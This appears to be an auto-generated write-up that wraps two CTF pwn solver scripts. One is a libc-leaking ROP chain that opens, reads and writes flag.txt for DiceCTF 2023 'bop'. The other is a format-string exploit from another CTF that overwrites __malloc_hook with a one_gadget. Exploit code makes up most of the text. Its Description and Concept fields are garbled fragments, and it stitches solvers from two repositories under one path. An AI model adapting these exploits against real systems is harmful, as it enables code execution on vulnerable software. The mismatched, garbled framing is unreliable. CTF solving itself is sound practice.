# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-378EB06D1A632156`
> Repository: DiceGang/dicectf-2023-challenges
> Original path: pwn/bop/solve/solve.py
> Source: https://github.com/DiceGang/dicectf-2023-challenges/blob/938afcc0a09a2bebedd5d1c18d13b363ff1d54c7/pwn/bop/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Dicectf 2023 Challenges
**Difficulty:** 

## Description

!/usr/bin/env python3 ld = ELF("./ld-2.23.so") # good luck pwning :)

## Concept

!/usr/bin/env python3 ld = ELF("./ld-2.23.so") # good luck pwning :)

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation
- Python
- solver

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 # good luck pwning :)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./bop_patched")
libc = ELF("./libc-2.31.so")
ld = ELF("./ld-2.31.so")

context.binary = exe

def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.DEBUG:
            gdb.attach(r)
    else:
        r = remote("mc.ax", 30284)

    return r

def main():
    r = conn()

    # good luck pwning :)

    rdi = 0x4013d3
    p = flat([
        b'A' * 0x28,
        rdi, 
        exe.got['printf'],
        rdi+1,
        exe.plt['printf'],
        rdi+1,
        0x4012f9,
    ])
    r.recvuntil(b'Do you bop? ')
    r.sendline(p)
    libc.address = unpack(r.recv(6).ljust(8, b'\x00')) - libc.sym['printf']
    log.info(hex(libc.address))
    r.recvuntil(b'Do you bop?')

    rax = libc.address + 0x36174
    rsi = libc.address + 0x2601f
    rdx = libc.address + 0x142c92
    syscall = libc.address + 0x630a9
    # 0x000000000009a0cf : mov qword ptr [rax], rdi ; ret
    www = libc.address + 0x9a0cf

    buf = exe.bss() + 0x100
    p = flat([
        b'A' * 0x28,
        rax, buf, rdi, b'flag.txt', www,
        rdi,  buf, rsi, 0, rdx, 0, rax, constants.SYS_open, syscall,
        rdi, 3, rsi, buf, rdx, 0x100, rax, constants.SYS_read, syscall,
        rdi, constants.STDOUT_FILENO, rsi, buf, rdx, 0x100, rax, constants.SYS_write, syscall,
    ])
    r.sendline(p)

    r.stream()

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python3 ld = ELF("./ld-2.23.so") # good luck pwning :)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./app")
libc = ELF("./libc.so.6")
# ld = ELF("./ld-2.23.so")

context.binary = exe

gs = """
b main
b malloc
b printf
c
"""
def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r, gs)
    else:
        r = remote("challenges.ctf.sd", 32896)

    return r

idx = 8
def main():
    r = conn()
    # good luck pwning :)
    # =================solver==============
    # 1- overwrite the __malloc_hook
    # 2- print a very big number of chars using the %c  so stack won't be able to store it so it will malloc a space from the heap and fires the malloc hook
    # 3- to bypass the $ filter just use the argument  no_dollars=True in the fmtstr_payload function
    #======================================
    r.recvuntil(b'[+] Clue: ')
    libc_leak = int(r.recvline().strip(), 16)
    log.info(f'leak libc @: {hex(libc_leak)}')
    libc_base = libc_leak - 0x3c5620
    log.info(f'libc base @: {hex(libc_base)}')
    malloc_hook = libc_leak - 0xb10
    log.info(f'malloc hook @: {hex(malloc_hook)}')
    one_gadget = libc_base + 0x4527a
    writes = {
        malloc_hook: one_gadget
    }
    payload = fmtstr_payload(idx, writes, write_size='byte', no_dollars=True)
    print(len(payload))
    print(payload)
    r.sendline(payload)
    r.sendline(b'%100000c')

    r.interactive()

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `DiceGang/dicectf-2023-challenges`
- Path: `pwn/bop/solve/solve.py`
- Commit: `938afcc0a09a2bebedd5d1c18d13b363ff1d54c7`
- URL: https://github.com/DiceGang/dicectf-2023-challenges/blob/938afcc0a09a2bebedd5d1c18d13b363ff1d54c7/pwn/bop/solve/solve.py
- Source: https://github.com/0xL4ugh/0xL4ugh-CTF-V5-public/blob/4d960bc7355ed178b1949bdfffcc9cbd8f65ea55/pwn/Zoro's%20Blind%20Path/solver/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
